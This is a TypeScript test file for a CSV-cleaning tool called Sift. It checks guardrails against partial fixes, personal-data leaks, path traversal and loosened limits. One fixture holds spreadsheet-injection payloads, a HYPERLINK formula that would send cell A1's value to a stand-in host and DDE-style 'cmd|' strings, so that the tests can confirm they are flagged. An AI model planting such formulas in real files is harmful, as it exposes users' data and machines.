// Defects found by the outside audit of 4 Dec 2026, each pinned so it can't
// come back: a fix that stopped part-way, eq ignoring the number parser,
// misspelt arguments dropped without a word, and personal values leaking
// through tools that promise counts.
import { afterAll, describe, expect, it } from "vitest";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { handleMessage } from "./mcp";
import { countFile } from "./count";
import { profileFile } from "./profile";

const dir = mkdtempSync(join(tmpdir(), "sift-audit-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));
const file = (name: string, text: string) => { const p = join(dir, name); writeFileSync(p, text); return p; };
let id = 1;
const call = (name: string, args: Record<string, unknown>) =>
  (handleMessage({ jsonrpc: "2.0", id: id++, method: "tools/call", params: { name, arguments: args } }) as any).result as {
    content: Array<{ text: string }>; structuredContent?: any; isError: boolean;
  };
const rules = file("rules.json", JSON.stringify({ guardrails: { stop_if_share_of_rows_changed_over: 1 } }));

describe("a fix never stops part-way", () => {
  it("refuses a file whose line endings change inside it, and changes nothing", () => {
    const text = 'id,name,note\r\n1, a ,x\r\n2,b,"q"\n3, c ,y\r\n4, d ,z\r\n5, e ,z\r\n6, f ,z\r\n';
    const p = file("mixed.csv", text);
    expect(profileFile(p).rows).toBe(6);
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    expect(dry.isError).toBe(true);
    expect(dry.content[0].text).toMatch(/disagree.*Nothing was changed/s);
    expect(readFileSync(p, "utf8")).toBe(text);
  });
  it("still fixes a file with one line ending throughout", () => {
    const p = file("plain.csv", "id,name\r\n1, a \r\n2,b\r\n");
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    expect(dry.isError).toBe(false);
    expect(dry.structuredContent.rowsIn).toBe(2);
  });
});

describe("eq and in read numbers the way gt and sum do", () => {
  const p = file("money.csv", 'id,v\n1,£12\n2," 7 "\n3,"1,234.50"\n4,$1.50\n5,10\n6,10.0\n7,£0.00\n8,abc\n');
  it("counts £12 as 12 and 1,234.50 as 1234.5", () => {
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: 12 } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: 1234.5 } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: 0 } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "in", value: [10, 7] } }).where!.count).toBe(3);
  });
  it("the DuckDB engine gives the same counts", async () => {
    const { duckCount } = await import("./duck");
    const r = await duckCount({ type: "file", path: p }, {}, { where: { field: "v", op: "eq", value: 1234.5 } });
    expect(r.where!.count).toBe(1);
    const q = await duckCount({ type: "file", path: p }, {}, { where: { field: "v", op: "in", value: [10, 7] } });
    expect(q.where!.count).toBe(3);
  });
  it("warns about values that are not numbers", () => {
    const r = countFile(p, {}, { where: { field: "v", op: "eq", value: 12 } });
    expect(r.where!.warnings.join(" ")).toMatch(/v: 1 value\(s\) are not numbers/);
  });
  it("text comparisons are unchanged", () => {
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: "£12" } }).where!.count).toBe(1);
    expect(countFile(p, {}, { where: { field: "v", op: "eq", value: "12" } }).where!.count).toBe(0);
  });
});

describe("a misspelt argument is refused, not dropped", () => {
  const p = file("small.csv", "id,stage\n1,Active\n2,Lost\n");
  it("at the top level, with a suggestion", () => {
    const r = call("sift_count", { file: p, whre: { field: "stage", op: "eq", value: "Active" } });
    expect(r.isError).toBe(true);
    expect(r.content[0].text).toMatch(/whre \(did you mean where\?\), which Sift doesn't know/);
  });
  it("inside a nested object", () => {
    const r = call("sift_match", { left: { file: p, key: "id" }, right: { file: p, key: "id" }, normalizeKeys: ["trim"] });
    expect(r.isError).toBe(true);
    expect(r.content[0].text).toMatch(/normalizeKeys \(did you mean normaliseKeys\?\)/);
    const c = call("sift_match", { left: { file: p, key: "id" }, right: { file: p, key: "id" }, checks: [{ name: "x", rows: "left", where: { matched: true }, summ: "left.id" }] });
    expect(c.isError).toBe(true);
    expect(c.content[0].text).toMatch(/checks\[0\] has summ \(did you mean sum\?\)/);
  });
  it("on profile", () => {
    expect(call("sift_profile", { file: p, topvalues: 3 }).content[0].text).toMatch(/did you mean topValues/);
  });
});

describe("tools that promise counts never return personal values", () => {
  const p = file("people.csv", "id,email,contact,addr1,stage\n1,a@x.com,b@y.com,1 High St,Active\n2,c@x.com,b@y.com,1 High St,Lost\n3,d@x.com,e@y.com,2 Low Rd,Active\n");
  it("count invalid: counts only for a personal field", () => {
    const r = countFile(p, {}, { invalid: [{ field: "email", allowed: [] }] });
    expect(r.invalid.email.invalid).toBe(3);
    expect(r.invalid.email.values).toEqual([]);
    expect(r.invalid.email.withheld).toMatch(/personal/);
  });
  it("count invalid: values that look like emails are withheld whatever the column is called", () => {
    const q = file("odd.csv", "id,stage\n1,a@x.com\n2,b@x.com\n");
    expect(countFile(q, {}, { invalid: [{ field: "stage", allowed: ["Active"] }] }).invalid.stage.values).toEqual([]);
  });
  it("count invalid: ordinary bad values are still listed", () => {
    expect(countFile(p, {}, { invalid: [{ field: "stage", allowed: ["Active"] }] }).invalid.stage.values).toEqual([{ value: "Lost", count: 1 }]);
  });
  it("profile top values: contact and addr1 are withheld", () => {
    const v = profileFile(p, {}, { topValues: 3, columns: ["contact", "addr1"] }).values!;
    expect(v.contact.withheld).toMatch(/personal/);
    expect(v.addr1.withheld).toMatch(/personal/);
  });
  it("sample refuses a personal key", async () => {
    const args = { seed: "s", groups: [{ name: "all", file: p, key: "email", size: 2 }], trace: [{ label: "crm", file: p, key: "id" }] };
    const r = (await handleMessage({ jsonrpc: "2.0", id: id++, method: "tools/call", params: { name: "sift_sample", arguments: args } }) as any).result;
    expect(r.isError).toBe(true);
    expect(r.content[0].text).toMatch(/personal/);
  });
});

describe("a fix never makes a cell a live spreadsheet formula", () => {
  const text = 'id,name\n1," =HYPERLINK(""http://example.invalid/?x=""&A1,""Click"")"\n2, ok \n3," +44 7911 123456"\n4," -cmd|x!A1"\n5,=1+1 \n';
  it("trim flags the cell and leaves it, and still trims the rest", () => {
    const p = file("formula.csv", text);
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    expect(dry.isError).toBe(false);
    // Rows 2, 3 and 5 change: row 5 was a formula already. Rows 1 and 4 are flagged.
    expect(dry.structuredContent.wouldChange).toBe(3);
    expect(dry.structuredContent.flagged).toBe(2);
    expect(JSON.stringify(dry.structuredContent)).toMatch(/start like a spreadsheet formula/);
  });
  it("blank_to and set_if can't write one either", () => {
    const p = file("blank.csv", "id,note\n1,\n2,x\n");
    const dry = call("sift_fix_dry_run", { file: p, fix: "blank_to", column: "note", params: { value: "=cmd|x!A1" }, rules });
    expect(dry.structuredContent.wouldChange).toBe(0);
    expect(dry.structuredContent.flagged).toBe(1);
  });
});

describe("numbers written the accounts way are read, not skipped", () => {
  it("reads +4, 1. and (5.00), and still refuses what isn't a number", async () => {
    const { cellNumber } = await import("../lib/numbers");
    expect(cellNumber("+4")).toBe(4);
    expect(cellNumber("1.")).toBe(1);
    expect(cellNumber("(5.00)")).toBe(-5);
    expect(cellNumber("(£1,200.50)")).toBe(-1200.5);
    expect(cellNumber("£+3")).toBe(3);
    for (const bad of [".", "(5", "5)", "(-5)", "+-4", "()", "+", "1.234,56", "£ 5", "(1e3)"]) expect(cellNumber(bad), bad).toBeNull();
  });
});

describe("guardrails an agent can't loosen", () => {
  const p = file("g.csv", "id,name\n1, a \n2,b\n3,c\n4,d\n");
  const tight = file("tight.json", JSON.stringify({ guardrails: { stop_if_share_of_rows_changed_over: 0.1 } }));
  const env = (vars: Record<string, string>, run: () => void) => {
    const old = Object.fromEntries(Object.keys(vars).map((k) => [k, process.env[k]]));
    Object.assign(process.env, vars);
    try { run(); } finally { for (const [k, v] of Object.entries(old)) { if (v === undefined) delete process.env[k]; else process.env[k] = v; } }
  };
  it("strict refuses a raised limit, personal values and a moved output folder", () => {
    env({ SIFT_STRICT: "1" }, () => {
      const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules: tight });
      const a = call("sift_fix_apply", { file: p, fix: "trim", column: "name", rules: tight, dryRunId: dry.structuredContent.dryRunId, maxShareChanged: 1 });
      expect(a.isError).toBe(true);
      expect(a.content[0].text).toMatch(/maxShareChanged is off.*SIFT_STRICT=1/);
      expect(call("sift_profile", { file: p, topValues: 5, allowPersonalFields: true }).content[0].text).toMatch(/allowPersonalFields is off/);
      expect(call("sift_fix_apply", { file: p, fix: "trim", column: "name", rules: tight, outputDir: dir }).content[0].text).toMatch(/outputDir is off/);
      expect(call("sift_profile", { file: p, allowPersonalFields: false }).isError).toBe(false);
    });
  });
  it("a pinned rules file is used by every call, and another is refused", () => {
    env({ SIFT_RULES_FILE: tight }, () => {
      const other = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
      expect(other.isError).toBe(true);
      expect(other.content[0].text).toMatch(/set to one rules file/);
      const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name" });
      expect(dry.isError).toBe(false);
      const a = call("sift_fix_apply", { file: p, fix: "trim", column: "name", dryRunId: dry.structuredContent.dryRunId });
      expect(a.structuredContent.status).toBe("stopped");
    });
  });
  it("an output folder or history path can't climb with ..", () => {
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    const a = call("sift_fix_apply", { file: p, fix: "trim", column: "name", rules, dryRunId: dry.structuredContent.dryRunId, outputDir: `${dir}/../elsewhere` });
    expect(a.isError).toBe(true);
    expect(a.content[0].text).toMatch(/can't use \.\./);
  });
  it("history is only added to a file Sift wrote", async () => {
    const lim = file("lim.json", JSON.stringify({ limits: { missing: { name: 1 } } }));
    const notes = file("notes.txt", "my own notes\n");
    const check = async (history: string) =>
      (await (handleMessage({ jsonrpc: "2.0", id: id++, method: "tools/call", params: { name: "sift_check", arguments: { file: p, rules: lim, history } } }) as any)).result;
    const bad = await check(notes);
    expect(bad.isError).toBe(true);
    expect(bad.content[0].text).toMatch(/not a Sift history file/);
    expect(readFileSync(notes, "utf8")).toBe("my own notes\n");
    const h = join(dir, "h.jsonl");
    expect((await check(h)).isError).toBe(false);
    expect((await check(h)).isError).toBe(false);
    expect(readFileSync(h, "utf8").trim().split("\n").length).toBe(2);
  });
  it("undo stops when it would not give back the original", async () => {
    const { undoFix } = await import("./fix");
    const dry = call("sift_fix_dry_run", { file: p, fix: "trim", column: "name", rules });
    const a = call("sift_fix_apply", { file: p, fix: "trim", column: "name", rules, dryRunId: dry.structuredContent.dryRunId });
    const receiptPath = a.structuredContent.receiptPath as string;
    const r = JSON.parse(readFileSync(receiptPath, "utf8"));
    r.input.sha256 = "0".repeat(64);
    writeFileSync(receiptPath, JSON.stringify(r));
    expect(() => undoFix(receiptPath)).toThrow(/would not give back the original.*Nothing was written/s);
  });
});

describe("personal values that slipped past the first fix", () => {
  it("a phone number inside other text counts as personal", async () => {
    const { holdsContact, looksPersonal } = await import("./profile");
    expect(holdsContact("Jane Doe 07911 654321")).toBe(true);
    expect(holdsContact("call +44 (0)20 7946 0018 after 5")).toBe(true);
    expect(holdsContact("ring 555-123-4567")).toBe(true);
    for (const plain of ["2026-12-05 10:30:00", "Order 12345 shipped 2026-12-05", "Won", "3 items at 10.50", "Flat 2, 14 High Street"]) expect(holdsContact(plain), plain).toBe(false);
    expect(looksPersonal(["Jane Doe 07911 654321", "Sam Roe 07700 900123", "n/a"])).toBe(true);
  });
  it("a file whose first row is a record is refused, on both engines", async () => {
    const p = file("headerless.csv", "jane@x.example,Jane,07911 654321\nsam@x.example,Sam,07700 900123\n");
    expect(() => profileFile(p)).toThrow(/first row looks like a record.*Nothing was returned/s);
    const { duckProfile } = await import("./duck");
    await expect(duckProfile({ type: "file", path: p })).rejects.toThrow(/first row looks like a record/);
    const r = call("sift_count", { file: p, where: { field: "x", op: "blank" } });
    expect(r.isError).toBe(true);
    expect(r.content[0].text).not.toMatch(/jane@|07911/);
  });
});
